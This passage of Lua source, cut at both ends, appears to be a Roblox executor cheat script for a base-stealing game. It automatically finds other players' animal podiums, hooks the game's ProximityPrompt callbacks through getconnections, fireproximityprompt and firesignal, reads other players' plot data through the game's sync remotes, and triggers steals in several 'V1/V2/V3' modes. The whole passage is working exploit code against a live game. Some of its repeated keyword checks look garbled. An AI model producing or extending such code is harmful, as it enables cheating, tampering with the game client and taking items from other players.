local hum = char and char:FindFirstChildOfClass("Humanoid")
local speed = 0
if root then
local v = root.AssemblyLinearVelocity or root.Velocity
speed = Vector3.new(v.X, 0, v.Z).Magnitude
elseif hum then
speed = hum.WalkSpeed or 0
end
if speed >= 40 then
A.lastSpeed = speed
end
return A.lastSpeed or 62
end
local function getAutoGrabRadius()
local r
if _G.PulseAutoRadiusEnabled == true then
r = math.clamp(getDetectedPlayerSpeed() + 1, 1, 500)
else
r = tonumber(autoStealRadius) or A.radius or 62
end
return math.clamp(r, 1, 500)
end
local function getAutoGrabPauseFraction()
-- no pause by default: if _G.XYRONStealPause ~= true → treat as close-enough always (100%)
if _G.XYRONStealPause ~= true then
return 1.0 -- full 0-100 without waiting
end
local pct = tonumber(autoStealV1PausePercent) or 75
pct = math.clamp(pct, 1, 99)
return pct / 100
end
local function isMyPlotByName(plotName)
local plots = workspace:FindFirstChild("Plots")
if not plots then
return false
end
local plot = plots:FindFirstChild(plotName)
if not plot then
return false
end
local sign = plot:FindFirstChild("PlotSign")
if sign then
local yb = sign:FindFirstChild("YourBase")
if yb and yb:IsA("BillboardGui") then
return yb.Enabled == true
end
local frame = sign:FindFirstChild("SurfaceGui") and sign.SurfaceGui:FindFirstChild("Frame")
local label = frame and frame:FindFirstChild("TextLabel")
if label then
local owner = label.Text:gsub("'s [Bb]ase$", ""):gsub("%s+$", "")
if LP.DisplayName and owner == LP.DisplayName then
return true
end
if LP.Name and owner == LP.Name then
return true
end
end
end
return false
end
local function findNearestPrompt()
local char = LP.Character
if not char then
return nil
end
local root = char:FindFirstChild("HumanoidRootPart")
if not root then
return nil
end
local plots = workspace:FindFirstChild("Plots")
if not plots then
return nil
end
local activeRadius = getAutoGrabRadius()
local nearest, dist = nil, math.huge
for _, plot in ipairs(plots:GetChildren()) do
if not isMyPlotByName(plot.Name) then
local pods = plot:FindFirstChild("AnimalPodiums")
if pods then
for _, pod in ipairs(pods:GetChildren()) do
local base = pod:FindFirstChild("Base")
local sp = base and base:FindFirstChild("Spawn")
if sp then
local d = (sp.Position - root.Position).Magnitude
if d <= activeRadius and d < dist then
local att = sp:FindFirstChild("PromptAttachment")
local prompts = {}
if att then
for _, prompt in ipairs(att:GetChildren()) do
if prompt:IsA("ProximityPrompt") then table.insert(prompts, prompt) end
end
end
if sp then
for _, obj in ipairs(sp:GetDescendants()) do
if obj:IsA("ProximityPrompt") then table.insert(prompts, obj) end
end
end
for _, prompt in ipairs(prompts) do
local act = tostring(prompt.ActionText or ""):lower()
local ok = act:find("steal", 1, true) or act:find("steal", 1, true) or act:find("steal", 1, true)
or act:find("grab", 1, true) or act:find("take", 1, true) or act == ""
if ok or prompt.Enabled then
nearest, dist = prompt, d
end
end
end
end
end
end
end
end
return nearest
end
local function executeSteal(prompt)
if A.isStealing then
return
end
if not prompt then
return
end
if not A.data[prompt] then
A.data[prompt] = { hold = {}, trigger = {}, ready = true }
if getconnections then
local okHold, holds = pcall(getconnections, prompt.PromptButtonHoldBegan)
if okHold and type(holds) == "table" then
for _, c in ipairs(holds) do
if c.Function then
table.insert(A.data[prompt].hold, c.Function)
end
end
end
local okTrig, triggers = pcall(getconnections, prompt.Triggered)
if okTrig and type(triggers) == "table" then
for _, c in ipairs(triggers) do
if c.Function then
table.insert(A.data[prompt].trigger, c.Function)
end
end
end
end
end
local data = A.data[prompt]
if not data.ready then
return
end
data.ready = false
A.isStealing = true
A.stealStartTime = tick()
A.paused = false
A.pauseStarted = nil
A.pausedDuration = 0
barSet(0, "STEALING")
local targetPart = prompt:FindFirstAncestorWhichIsA("BasePart")
local restarting = false
local pauseFraction = (function()
if _G.XYRONStealPause == true or (St and St.stealPause == true) then
return math.clamp(((St and St.stealPausePct) or 75) / 100, 0.3, 0.95)
end
return 1 -- không pause: full 0→100 liên tục
end)()
local finishFraction = 1 - pauseFraction
local function modeStillActive()
return A.enabled and (selectedStealMode == "Normal" or selectedStealMode == "V1") and A.isStealing
end
local function isTargetInCurrentRadius()
local char = LP.Character
local root = char and char:FindFirstChild("HumanoidRootPart")
local radius = getAutoGrabRadius()
return root
and targetPart
and targetPart.Parent
and (root.Position - targetPart.Position).Magnitude <= radius
end
local function isCloseEnoughToGrab()
-- Stand gần brainrot / cột (prompt Steal hiện) → cho lên 100%
local char = LP.Character
local root = char and char:FindFirstChild("HumanoidRootPart")
if not root or not targetPart or not targetPart.Parent then
return false
end
local closeRange = 10
pcall(function()
if prompt and prompt.Parent then
local mad = tonumber(prompt.MaxActivationDistance)
if mad and mad > 0 then
closeRange = math.max(mad, 8)
end
end
end)
closeRange = math.clamp(closeRange, 6, 15)
return (root.Position - targetPart.Position).Magnitude <= closeRange
end
local function canStillGrab()
-- Nới rất rộng khi đang steal — tránh reset sớm 60-80%
if not prompt or not prompt.Parent then
return false
end
if not targetPart or not targetPart.Parent then
return prompt.Parent ~= nil
end
local char = LP.Character
local root = char and char:FindFirstChild("HumanoidRootPart")
if not root then return true end
local radius = getAutoGrabRadius()
local extra = math.max(radius * 1.5, 80) -- nới mạnh, không reset giữa chừng
local d = (root.Position - targetPart.Position).Magnitude
return d <= (radius + extra)
end
local function restartFromZero()
if restarting then
return
end
restarting = true
A.paused = false
A.pauseStarted = nil
A.pausedDuration = 0
if A.progressConn then
A.progressConn:Disconnect()
A.progressConn = nil
end
barReset()
data.ready = true
A.isStealing = false
end
if A.progressConn then
A.progressConn:Disconnect()
end
A.progressConn = RunService.Heartbeat:Connect(function()
if not A.isStealing then
if A.progressConn then
A.progressConn:Disconnect()
A.progressConn = nil
end
return
end
if not A.enabled or (selectedStealMode ~= "Normal" and selectedStealMode ~= "V1") then
restartFromZero()
return
end
-- Chỉ abort nếu prompt biến mất; giữ bar + steal khi còn hold brainrot
if not prompt or not prompt.Parent then
restartFromZero()
return
end
if not canStillGrab() then
-- quá xa thật sự mới pause, không reset về 0 ngay
if not A.paused then
A.paused = true
A.pauseStarted = tick()
end
elseif A.paused then
A.pausedDuration = (A.pausedDuration or 0) + (tick() - (A.pauseStarted or tick()))
A.paused = false
A.pauseStarted = nil
end
local pf = getAutoGrabPauseFraction()
if A.paused then
barSet(pf, "STEALING")
return
end
local elapsed = tick() - A.stealStartTime - (A.pausedDuration or 0)
barSet(math.clamp(elapsed / (A.duration or 2.0), 0, pf), "STEALING")
end)
task.spawn(function()
-- Fire hold callbacks
for _, fn in ipairs(data.hold) do
task.spawn(function() pcall(fn) end)
end
-- Luôn thử native hold + fireproximityprompt (V1 fix khi getconnections rỗng)
pcall(function()
if prompt.InputHoldBegin then prompt:InputHoldBegin() end
end)
if fireproximityprompt then
pcall(function()
fireproximityprompt(prompt)
end)
pcall(function()
fireproximityprompt(prompt, 1)
end)
end
if #data.hold == 0 and #data.trigger == 0 then
pcall(function()
if fireproximityprompt then
fireproximityprompt(prompt, A.duration or 1.3)
end
end)
end
local dur = tonumber(A.duration) or 2.0
local holdStart = tick()
local wasAbleToGrab = false

-- Đã đứng sẵn ở cột (≤2 stud): steal NORMAL full 0 → 100%
if isCloseEnoughToGrab() or (not (_G.XYRONStealPause == true or (St and St.stealPause == true))) then
-- No pause / đang sát cột: full 0→100, chỉ hủy nếu prompt mất / quá xa
while tick() - holdStart < dur do
if not modeStillActive() or not canStillGrab() then
restartFromZero()
return
end
local p = math.clamp((tick() - holdStart) / dur, 0, 1)
barSet(p, "STEALING")
if p >= 0.999 then break end
task.wait()
end
barSet(1, "STEALING")
wasAbleToGrab = true
else
-- Ngoài cột: chỉ lên 75% rồi giữ
while tick() - holdStart < dur * pauseFraction do
if not modeStillActive() or not canStillGrab() then
restartFromZero()
return
end
-- Trong lúc tụ 75%, nếu bước vào cột → chuyển normal lên 100%
if isCloseEnoughToGrab() then
local cur = math.clamp((tick() - holdStart) / dur, 0, pauseFraction)
local remainStart = tick()
local remainDur = dur * (1 - cur)
while tick() - remainStart < remainDur do
if not modeStillActive() or not canStillGrab() or not isCloseEnoughToGrab() then
restartFromZero()
return
end
local p = cur + (1 - cur) * math.clamp((tick() - remainStart) / remainDur, 0, 1)
barSet(p, "STEALING")
task.wait()
end
barSet(1, "STEALING")
wasAbleToGrab = true
break
end
local p = math.clamp((tick() - holdStart) / dur, 0, pauseFraction)
barSet(p, "STEALING")
task.wait()
end

if not wasAbleToGrab then
barSet(pauseFraction, "STEALING") -- ngoài cột: đứng 75%
A.paused = true
A.pauseStarted = tick()
-- Wait lại gần cột/brainrot → tăng 75% → 100% như normal
while modeStillActive() do
if not canStillGrab() then
restartFromZero()
return
end
if isCloseEnoughToGrab() then
wasAbleToGrab = true
break
end
task.wait()
end
if not modeStillActive() or not canStillGrab() then
restartFromZero()
return
end
if wasAbleToGrab then
A.pausedDuration = (A.pausedDuration or 0) + (tick() - (A.pauseStarted or tick()))
A.paused = false
A.pauseStarted = nil
local finishStart = tick()
local finishDur = dur * (1 - pauseFraction)
while tick() - finishStart < finishDur do
if not modeStillActive() or not canStillGrab() or not isCloseEnoughToGrab() then
restartFromZero()
return
end
local fp = pauseFraction + (1 - pauseFraction) * math.clamp((tick() - finishStart) / finishDur, 0, 1)
barSet(fp, "STEALING")
task.wait()
end
barSet(1, "STEALING")
end
end
end

if wasAbleToGrab then
-- bar 100% + fire steal thật
A.paused = false
A.pauseStarted = nil
barSet(1, "STEALING")
for _, fn in ipairs(data.trigger) do
task.spawn(fn)
end
if fireproximityprompt then
pcall(function() fireproximityprompt(prompt, A.duration or 1.3) end)
pcall(function() fireproximityprompt(prompt, 1) end)
pcall(function() fireproximityprompt(prompt) end)
end
pcall(function()
if firesignal then
pcall(firesignal, prompt.Triggered)
end
end)
pcall(function()
if _G.AutoCarrySpeed and _G.AutoCarrySpeed.WatchPickup then
_G.AutoCarrySpeed.WatchPickup(1.25)
end
end)
if A.progressConn then
A.progressConn:Disconnect()
A.progressConn = nil
end
barSet(1, "SUCCESS")
-- 100% → 0 NGAY lập tức
_G.AceStealBarProgress = 0
barReset()
if _G.StealBar and _G.StealBar.Reset then pcall(_G.StealBar.Reset) end
data.ready = true
A.isStealing = false
A.paused = false
A.pauseStarted = nil
A.pausedDuration = 0
-- micro-yield rồi Heartbeat sẽ pick target lại ngay
task.defer(function()
if not A.enabled then return end
if A.isStealing then return end
local t2 = findNearestPrompt and findNearestPrompt()
if t2 then
pcall(executeSteal, t2)
end
end)
else
-- No pause: vẫn reset 0 ngay để đầy lại
barReset()
data.ready = true
A.isStealing = false
restartFromZero()
end
end)
end
_G.AceNormalAutoStealSetRadius = function(v)
local n = tonumber(v)
if n then
A.radius = n
end
end
_G.AceNormalAutoStealStop = function()
A.enabled = false
A.isStealing = false
A.paused = false
A.pauseStarted = nil
A.pausedDuration = 0
if A.conn then
A.conn:Disconnect()
A.conn = nil
end
if A.progressConn then
A.progressConn:Disconnect()
A.progressConn = nil
end
barReset()
end
_G.AceNormalAutoStealStart = function()
A.radius = tonumber(autoStealRadius) or A.radius or 62
A.duration = 1.3
A.enabled = true
if A.conn then
A.conn:Disconnect()
A.conn = nil
end
A.conn = RunService.Heartbeat:Connect(function()
if not A.enabled then
return
end
if (selectedStealMode ~= "Normal" and selectedStealMode ~= "V1") then
_G.AceNormalAutoStealStop()
return
end
if A.isStealing then
return
end
local target = findNearestPrompt()
if target then
executeSteal(target)
end
end)
end
_G.AceNormalAutoStealSync = function()
if (selectedStealMode == "Normal" or selectedStealMode == "V1") and autoStealEnabled then
_G.AceNormalAutoStealStart()
else
_G.AceNormalAutoStealStop()
end
end
end
_G.__AceSetupNormalAutoSteal()

_G.__AceSetupSemiAutoSteal = function()
	_G.AceSemiSteal = _G.AceSemiSteal or {}
	local A = _G.AceSemiSteal
	if A.conn then pcall(function() A.conn:Disconnect() end); A.conn = nil end
	A.enabled = false
	A.holdMin = 1.3
	A.holdMax = 2.6
	A.entryDelay = 0.05
	A.cooldown = 0
	A.primeRange = 100
	A.radius = math.clamp(tonumber(autoStealRadius) or 10, 1, 100)
	A.conn = A.conn
	A.scanThread = A.scanThread
	A.plotSync = A.plotSync or {caches = {}, connections = {}}
	A.animals = A.animals or {}
	A.promptCache = A.promptCache or {}
	A.internalCache = A.internalCache or {}
	A.state = A.state or {active = false, startTime = 0, phase = "idle", label = "", lastResult = "", lastResultTime = 0}
	local function barSet(p, label)
pcall(function()
if _G.StealBar then
_G.StealBar.SetState(label or "STEALING")
_G.StealBar.SetProgress(math.clamp(tonumber(p) or 0, 0, 1))
end
end)
	end
	local function barReset()
pcall(function()
if _G.StealBar then _G.StealBar.Reset() end
end)
	end
	local function rootPart()
local char = LP.Character
return char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso")) or nil
	end
	local function splitPath(path)
if typeof(path) == "table" then return path end
local out = {}
for part in string.gmatch(tostring(path), "[^%.]+") do
table.insert(out, tonumber(part) or part)
end
return out
	end
	local function resolvePath(path, root)
local current, parent, key = root, nil, nil
for _, part in ipairs(splitPath(path)) do
parent = current
key = part
current = current and current[part] or nil
end
return current, parent, key
	end
	local function applySyncDiff(channelName, packet)
local cache = A.plotSync.caches[channelName]
if typeof(cache) ~= "table" then return end
local path, action, a, b = packet[1], packet[2], packet[3], packet[4]
local current, parent, key = resolvePath(path, cache)
if action == "Changed" then
if parent ~= nil then parent[key] = a end
elseif action == "ArrayInsert" then
if current ~= nil then table.insert(current, b, a) end
elseif action == "ArrayRemoved" then
if current ~= nil then table.remove(current, b) end
elseif action == "DictionaryInsert" then
if current ~= nil then current[b] = a end
elseif action == "DictionaryRemoved" then
if current ~= nil then current[b] = nil end
end
	end
	local function attachPlotChannel(remote, plots, requestData)
if A.plotSync.connections[remote] then return end
local channelName = tostring(remote.Name)
if not plots:FindFirstChild(channelName) then return end
if requestData and A.plotSync.caches[channelName] == nil then
local ok, data = pcall(function() return requestData:InvokeServer(channelName) end)
A.plotSync.caches[channelName] = (ok and typeof(data) == "table") and data or {}
elseif A.plotSync.caches[channelName] == nil then
A.plotSync.caches[channelName] = {}
end
A.plotSync.connections[remote] = remote.OnClientEvent:Connect(function(queue)
for _, packet in ipairs(queue) do applySyncDiff(channelName, packet) end
end)
	end
	local function ensureSync()
if A.syncReady then return true end
local ok = pcall(function()
local rs = game:GetService("ReplicatedStorage")
A.packages = rs:WaitForChild("Packages", 10)
A.datas = rs:WaitForChild("Datas", 10)
A.plots = workspace:WaitForChild("Plots", 10)
if not (A.packages and A.datas and A.plots) then return end
A.animalsData = require(A.datas:WaitForChild("Animals", 10))
local sync = A.packages:WaitForChild("Synchronizer", 10)
A.channelFolder = sync:WaitForChild("Channel", 10)
A.routeRemote = sync:FindFirstChild("CommunicationRoute")
A.requestData = sync:FindFirstChild("RequestData")
for _, child in ipairs(A.channelFolder:GetChildren()) do
if child:IsA("RemoteEvent") then attachPlotChannel(child, A.plots, A.requestData) end
end
A.channelFolder.ChildAdded:Connect(function(child)
if child:IsA("RemoteEvent") then attachPlotChannel(child, A.plots, A.requestData) end
end)
A.routeRemote.OnClientEvent:Connect(function(actions)
for _, action in ipairs(actions) do
local kind, channelName = action[1], tostring(action[2])
if A.plots and A.plots:FindFirstChild(channelName) then
if kind == "ListenerAdded" then
local remote = A.channelFolder and A.channelFolder:FindFirstChild(channelName)
if remote and remote:IsA("RemoteEvent") then attachPlotChannel(remote, A.plots, A.requestData) end
elseif kind == "ListenerRemoved" then
for remote, conn in pairs(A.plotSync.connections) do
if tostring(remote.Name) == channelName then
pcall(function() conn:Disconnect() end)
A.plotSync.connections[remote] = nil
A.plotSync.caches[channelName] = nil
break
end
end
end
end
end
end)
A.syncReady = true
end)
return ok and A.syncReady == true
	end
	local function getPlotOwner(plot)
local sign = plot and plot:FindFirstChild("PlotSign")
local frame = sign and sign:FindFirstChild("SurfaceGui") and sign.SurfaceGui:FindFirstChild("Frame")
local label = frame and frame:FindFirstChild("TextLabel")
if not label or label.Text == "Empty Base" then return nil end
return label.Text:gsub("'s [Bb]ase$", ""):gsub("%s+$", "")
	end
	local function isMyBaseAnimal(animalData)
if not animalData or not animalData.plot or not A.plots then return false end
local plot = A.plots:FindFirstChild(animalData.plot)
if not plot then return false end
local owner = getPlotOwner(plot)
return owner == LP.DisplayName or owner == LP.Name
	end
	local function podiumFor(animalData)
local plot = A.plots and A.plots:FindFirstChild(animalData.plot)
local podiums = plot and plot:FindFirstChild("AnimalPodiums")
return podiums and podiums:FindFirstChild(animalData.slot) or nil
	end
	local function animalPos(animalData)
local podium = podiumFor(animalData)
return podium and podium:GetPivot().Position or nil
	end
	local function distToAnimal(animalData)
local root = rootPart()
local pos = animalPos(animalData)
return root and pos and (root.Position - pos).Magnitude or math.huge
	end
	local function findPromptForAnimal(animalData)
if not animalData then return nil end
local cached = A.promptCache[animalData.uid]
if cached and cached.Parent then return cached end
local podium = podiumFor(animalData)
local base = podium and podium:FindFirstChild("Base")
local spawn = base and base:FindFirstChild("Spawn")
if not spawn then return nil end
local function isStealPrompt(prompt)
if not prompt or not prompt:IsA("ProximityPrompt") then return false end
if prompt.Enabled == false then return false end
local act = tostring(prompt.ActionText or ""):lower()
if act:find("collect", 1, true) or act:find("collect", 1, true)
or act:find("collect", 1, true) or act:find("claim", 1, true) then
return false
end
if act:find("steal", 1, true) or act:find("steal", 1, true)
or act:find("steal", 1, true) or act:find("grab", 1, true)
or act:find("take", 1, true) or act == "" then
return true
end
return false
end
local attach = spawn:FindFirstChild("PromptAttachment")
local best = nil
if attach then
for _, prompt in ipairs(attach:GetChildren()) do
if isStealPrompt(prompt) then
best = prompt
break
end
end
end
if not best then
for _, obj in ipairs(spawn:GetDescendants()) do
if isStealPrompt(obj) then
best = obj
break
end
end
end
if best then
A.promptCache[animalData.uid] = best
end
return best
	end
	local function scanAllPlots()
if not ensureSync() then return 0 end
local newCache = {}
for _, plot in ipairs(A.plots:GetChildren()) do
local cache = A.plotSync.caches[plot.Name]
local animalList = cache and cache.AnimalList
if typeof(animalList) == "table" then
for slot, animalData in pairs(animalList) do
if type(animalData) == "table" then
local animalName = animalData.Index
local info = A.animalsData and A.animalsData[animalName]
if info then
table.insert(newCache, {
name = info.DisplayName or animalName,
plot = plot.Name,
slot = tostring(slot),
uid = plot.Name .. "_" .. tostring(slot),
})
end
end
end
end
end
A.animals = newCache
return #newCache
	end
	local function pickClosest()
local root = rootPart()
if not root then return nil end
local best, bestDist = nil, math.huge
for _, animalData in ipairs(A.animals) do
if not isMyBaseAnimal(animalData) then
local pos = animalPos(animalData)
local dist = pos and (root.Position - pos).Magnitude or math.huge
if dist <= (A.primeRange or 80) and dist < bestDist then
best, bestDist = animalData, dist
end
end
end
return best
	end
	local function buildCallbacks(prompt)
if not prompt then
return
end
local existing = A.internalCache[prompt]
if existing and (#(existing.holdCallbacks or {}) > 0 or #(existing.triggerCallbacks or {}) > 0) then
return
end
local data = {holdCallbacks = {}, triggerCallbacks = {}, ready = true}
if getconnections then
local okHold, holds = pcall(getconnections, prompt.PromptButtonHoldBegan)
if okHold and type(holds) == "table" then
local idx, conn
for idx, conn in ipairs(holds) do
if conn.Function then
data.holdCallbacks[#data.holdCallbacks + 1] = conn.Function
end
end
end
local okTrigger, triggers = pcall(getconnections, prompt.Triggered)
if okTrigger and type(triggers) == "table" then
local idx, conn
for idx, conn in ipairs(triggers) do
if conn.Function then
data.triggerCallbacks[#data.triggerCallbacks + 1] = conn.Function
end
end
end
end
A.internalCache[prompt] = data
	end
	local function executeSemi(prompt, animalData)
-- Auto Steal V2 Version 2 = FULL BloodHounds (message.txt) logic
if not prompt or not prompt.Parent or not animalData then
return false
end
buildCallbacks(prompt)
local data = A.internalCache[prompt]
if not data then
data = {holdCallbacks = {}, triggerCallbacks = {}, ready = true}
A.internalCache[prompt] = data
end
if not data.ready then
return false
end
-- refresh callbacks like BloodHounds buildStealCallbacks
if getconnections then
local hold, trig = {}, {}
local ok1, conns1 = pcall(getconnections, prompt.PromptButtonHoldBegan)
if ok1 and type(conns1) == "table" then
for _, conn in ipairs(conns1) do
if type(conn.Function) == "function" then
hold[#hold + 1] = conn.Function
end
end
end
local ok2, conns2 = pcall(getconnections, prompt.Triggered)
if ok2 and type(conns2) == "table" then
for _, conn in ipairs(conns2) do
if type(conn.Function) == "function" then
trig[#trig + 1] = conn.Function
end
end
end
if #hold > 0 or #trig > 0 then
data.holdCallbacks = hold
data.triggerCallbacks = trig
end
end

local function barSet(p, label)
p = math.clamp(tonumber(p) or 0, 0, 1)
_G.AceStealBarProgress = p
pcall(function()
if _G.StealBar and _G.StealBar.SetProgress then
_G.StealBar.SetProgress(p)
end
end)
pcall(function()
if _G.StealBar and _G.StealBar.SetState and label then
_G.StealBar.SetState(label)
end
end)
end
local function barReset()
_G.AceStealBarProgress = 0
pcall(function()
if _G.StealBar and _G.StealBar.SetProgress then
_G.StealBar.SetProgress(0)
end
end)
pcall(function()
if _G.StealBar and _G.StealBar.SetState then
_G.StealBar.SetState("IDLE")
end
end)
end

local HOLD_MIN = tonumber(A.holdMin) or 1.3
local HOLD_MAX = tonumber(A.holdMax) or 2.6
local ENTRY_DELAY = tonumber(A.entryDelay) or 0.3
local STEAL_RANGE = math.clamp(tonumber(A.radius) or tonumber(autoStealRadius) or 9, 1, 100)
local COOLDOWN = tonumber(A.cooldown) or 0.05
local ver = (autoStealV2Version == "V2") and "V2" or "V1"

data.ready = false
A.state.active = true
A.state.startTime = tick()
A.state.phase = "holding"
A.state.label = animalData.name or "Animal"

task.spawn(function()
local label = A.state.label
local startTime = A.state.startTime
local fired = false

-- ========== V2 = FULL BloodHounds executeStealAsync ==========
if ver == "V2" then
-- Phase 1: fire all holdCallbacks, wait HOLD_MIN (bar 0→1 over HOLD_MAX window)
for _, fn in ipairs(data.holdCallbacks or {}) do
task.spawn(function() pcall(fn) end)
end
local tHold = tick()
while A.enabled and (selectedStealMode == "Semi" or selectedStealMode == "V2") do
local elapsed = tick() - startTime
barSet(math.clamp(elapsed / HOLD_MAX, 0, 1), "STEALING")
if elapsed >= HOLD_MIN then break end
if not prompt.Parent then
A.state.active = false
A.state.phase = "idle"
data.ready = true
barReset()
return
end
-- abort nếu quá xa prime range
if distToAnimal(animalData) > (A.primeRange or 80) then
A.state.active = false
A.state.phase = "idle"
data.ready = true
barReset()
return
end
task.wait()
end

-- Phase 2: waitingRange — vào radius rồi trigger (BloodHounds exact)
A.state.phase = "waitingRange"
local alreadyInRange = distToAnimal(animalData) <= STEAL_RANGE
while A.enabled and (selectedStealMode == "Semi" or selectedStealMode == "V2") and prompt.Parent do
local elapsed = tick() - startTime
if elapsed > HOLD_MAX then break end
if distToAnimal(animalData) > (A.primeRange or 80) then break end
barSet(math.clamp(elapsed / HOLD_MAX, 0, 1), "STEALING")
if distToAnimal(animalData) <= STEAL_RANGE then
if not alreadyInRange then
task.wait(ENTRY_DELAY)
end
if A.enabled and (selectedStealMode == "Semi" or selectedStealMode == "V2") then
for _, fn in ipairs(data.triggerCallbacks or {}) do
task.spawn(function() pcall(fn) end)
end
-- BloodHounds chỉ dùng triggerCallbacks; giữ fireproximityprompt phụ
if fireproximityprompt then
pcall(function() fireproximityprompt(prompt) end)
end
pcall(function()
if _G.AutoCarrySpeed and _G.AutoCarrySpeed.WatchPickup then
_G.AutoCarrySpeed.WatchPickup(1.25)
end
end)
fired = true
end
if fired then
barSet(1, "SUCCESS")
-- 100% → 0 ngay, tiếp tục trong radius
barReset()
A.state.active = false
A.state.phase = "idle"
A.cooldown = 0
end
break
end
task.wait()
end
else
-- ========== V1 (giữ logic cũ Water-style 50% READY) ==========
for _, fn in ipairs(data.holdCallbacks or {}) do
task.spawn(function() pcall(fn) end)
end
A.state.phase = "holding"
while A.enabled and (selectedStealMode == "Semi" or selectedStealMode == "V2") do
local elapsed = tick() - startTime
barSet(math.clamp(elapsed / HOLD_MIN, 0, 1) * 0.5, "STEALING")
if elapsed >= HOLD_MIN then break end
if not prompt.Parent then break end
task.wait()
end
A.state.phase = "waitingRange"
barSet(0.5, "READY")
local alreadyInRange = distToAnimal(animalData) <= STEAL_RANGE
while A.enabled and (selectedStealMode == "Semi" or selectedStealMode == "V2") do
local elapsed = tick() - startTime
if elapsed > HOLD_MAX then break end
if not prompt or not prompt.Parent then break end
if distToAnimal(animalData) <= STEAL_RANGE then
if not alreadyInRange then
task.wait(ENTRY_DELAY)
end
if A.enabled and (selectedStealMode == "Semi" or selectedStealMode == "V2") then
for _, fn in ipairs(data.triggerCallbacks or {}) do
task.spawn(function() pcall(fn) end)
end
if fireproximityprompt then
pcall(function() fireproximityprompt(prompt, 1) end)
pcall(function() fireproximityprompt(prompt) end)
end
pcall(function()
if _G.AutoCarrySpeed and _G.AutoCarrySpeed.WatchPickup then
_G.AutoCarrySpeed.WatchPickup(1.25)
end
end)
fired = true
end
if fired then
barSet(1, "SUCCESS")
-- 100% → tiếp tục ngay (reset ở cuối executeSemi)
end
break
end
task.wait()
end
end

A.state.lastResult = fired and ("Stole " .. tostring(label)) or ("Missed window: " .. tostring(label))
A.state.active = false
A.state.phase = "idle"
A.state.lastResultTime = tick()
-- 100% → 0 ngay, không chờ cooldown dài — tiếp tục trong radius
if fired then
barSet(1, "SUCCESS")
end
barReset()
data.ready = true
end)
return true
	end

	local function ensureScanThread()
if A.scanThread then return end
A.scanThread = task.spawn(function()
while _G.AceSemiSteal do
if A.enabled or (selectedStealMode == "Semi" or selectedStealMode == "V2") then pcall(scanAllPlots) end
task.wait(5)
end
end)
	end
	_G.AceSemiAutoStealSetRadius = function(v)
local n = tonumber(v)
if n then A.radius = math.clamp(n, 1, 100) end
	end
	_G.AceSemiAutoStealStop = function()
A.enabled = false
if A.conn then A.conn:Disconnect(); A.conn = nil end
A.state.active = false
A.state.phase = "idle"
barReset()
	end
	_G.AceSemiAutoStealStart = function()
A.radius = math.clamp(tonumber(autoStealRadius) or A.radius or 10, 1, 100)
-- Water full profiles (Version1 / Version2)
local ver = (autoStealV2Version == "V2") and "V2" or "V1"
if ver == "V1" then
A.holdMin = 1.3
A.holdMax = 2.6
A.entryDelay = 0.05
A.cooldown = 0
A.primeRange = 80
else
A.holdMin = 1.3
A.holdMax = 2.6
A.entryDelay = 0.05
A.cooldown = 0
A.primeRange = 80
end
A.enabled = true
ensureSync()
ensureScanThread()
pcall(scanAllPlots)
if A.conn then A.conn:Disconnect(); A.conn = nil end
A.conn = RunService.Heartbeat:Connect(function()
if not A.enabled then return end
if (selectedStealMode ~= "Semi" and selectedStealMode ~= "V2") then _G.AceSemiAutoStealStop(); return end
if A.state.active then return end
local target = pickClosest()
if not target then return end
local prompt = findPromptForAnimal(target)
if prompt then executeSemi(prompt, target) end
end)
	end
	_G.AceSemiAutoStealSync = function()
if (selectedStealMode == "Semi" or selectedStealMode == "V2") and autoStealEnabled then
_G.AceSemiAutoStealStart()
else
_G.AceSemiAutoStealStop()
end
	end
end
_G.__AceSetupSemiAutoSteal()
_G.AceAutoStealSync = function()
	-- UI: V1=Normal | V2=Semi Version1 | V3=Semi Version2 (BloodHounds) — KHÔNG dùng AceV3
	if not autoStealEnabled then
if _G.AceNormalAutoStealStop then _G.AceNormalAutoStealStop() end
if _G.AceSemiAutoStealStop then _G.AceSemiAutoStealStop() end
if _G.AceV3AutoStealStop then pcall(_G.AceV3AutoStealStop) end
return
	end
	local mode = selectedStealMode
	if mode == "V1" then mode = "Normal" end
	if mode == "V2" then mode = "Semi"; autoStealV2Version = "V1" end
	if mode == "V3" then
-- V3 nút = Semi Version 2 full BloodHounds
mode = "Semi"
autoStealV2Version = "V2"
selectedStealMode = "Semi"
	end
	if mode == "Normal" then
if _G.AceSemiAutoStealStop then _G.AceSemiAutoStealStop() end
if _G.AceV3AutoStealStop then pcall(_G.AceV3AutoStealStop) end
if _G.AceNormalAutoStealStart then _G.AceNormalAutoStealStart() end
	elseif mode == "Semi" then
if _G.AceNormalAutoStealStop then _G.AceNormalAutoStealStop() end
if _G.AceV3AutoStealStop then pcall(_G.AceV3AutoStealStop) end
if _G.AceSemiAutoStealStart then _G.AceSemiAutoStealStart() end
	end
end

-- AUTO STEAL V3 (VYNX): proximity hold progress + decay
do
	local V3 = {enabled=false,conn=nil,progress=0,currentUid=nil,holding=false,holdPrompt=nil,cooldownUntil=0,lastHoldPulse=0}
	_G.AceV3Steal = V3
	local function v3Bar(p)
p = math.clamp(tonumber(p) or 0, 0, 1)
_G.AceStealBarProgress = p
pcall(function() if _G.StealBar and _G.StealBar.SetProgress then _G.StealBar.SetProgress(p) end end)
	end
	local function v3Release(prompt)
if not prompt then return end
pcall(function() if prompt.InputHoldEnd then prompt:InputHoldEnd() end end)
	end
	local function v3Hold(prompt)
if not prompt or not prompt.Parent then return end
pcall(function() if prompt.InputHoldBegin then prompt:InputHoldBegin() end end)
pcall(function() if fireproximityprompt then fireproximityprompt(prompt, 0) end end)
	end
	local function v3Trigger(prompt)
if not prompt then return end
pcall(function() if fireproximityprompt then fireproximityprompt(prompt, 1) end end)
pcall(function() if prompt.InputHoldEnd then prompt:InputHoldEnd() end end)
	end
	local function v3LiveDist(ad, hrp)
if not ad or not hrp then return math.huge end
local plots = workspace:FindFirstChild("Plots")
local plot = plots and plots:FindFirstChild(ad.plot)
local pods = plot and plot:FindFirstChild("AnimalPodiums")
local pod = pods and pods:FindFirstChild(ad.slot)
if pod then
local ok, pos = pcall(function() return pod:GetPivot().Position end)
if ok and pos then ad.worldPosition = pos; return (hrp.Position - pos).Magnitude end
end
if ad.worldPosition then return (hrp.Position - ad.worldPosition).Magnitude end
return math.huge
	end
	function _G.AceV3AutoStealStop()
V3.enabled = false
if V3.holdPrompt then v3Release(V3.holdPrompt) end
if V3.conn then pcall(function() V3.conn:Disconnect() end); V3.conn = nil end
V3.progress=0; V3.currentUid=nil; V3.holding=false; V3.holdPrompt=nil; V3.cooldownUntil=0
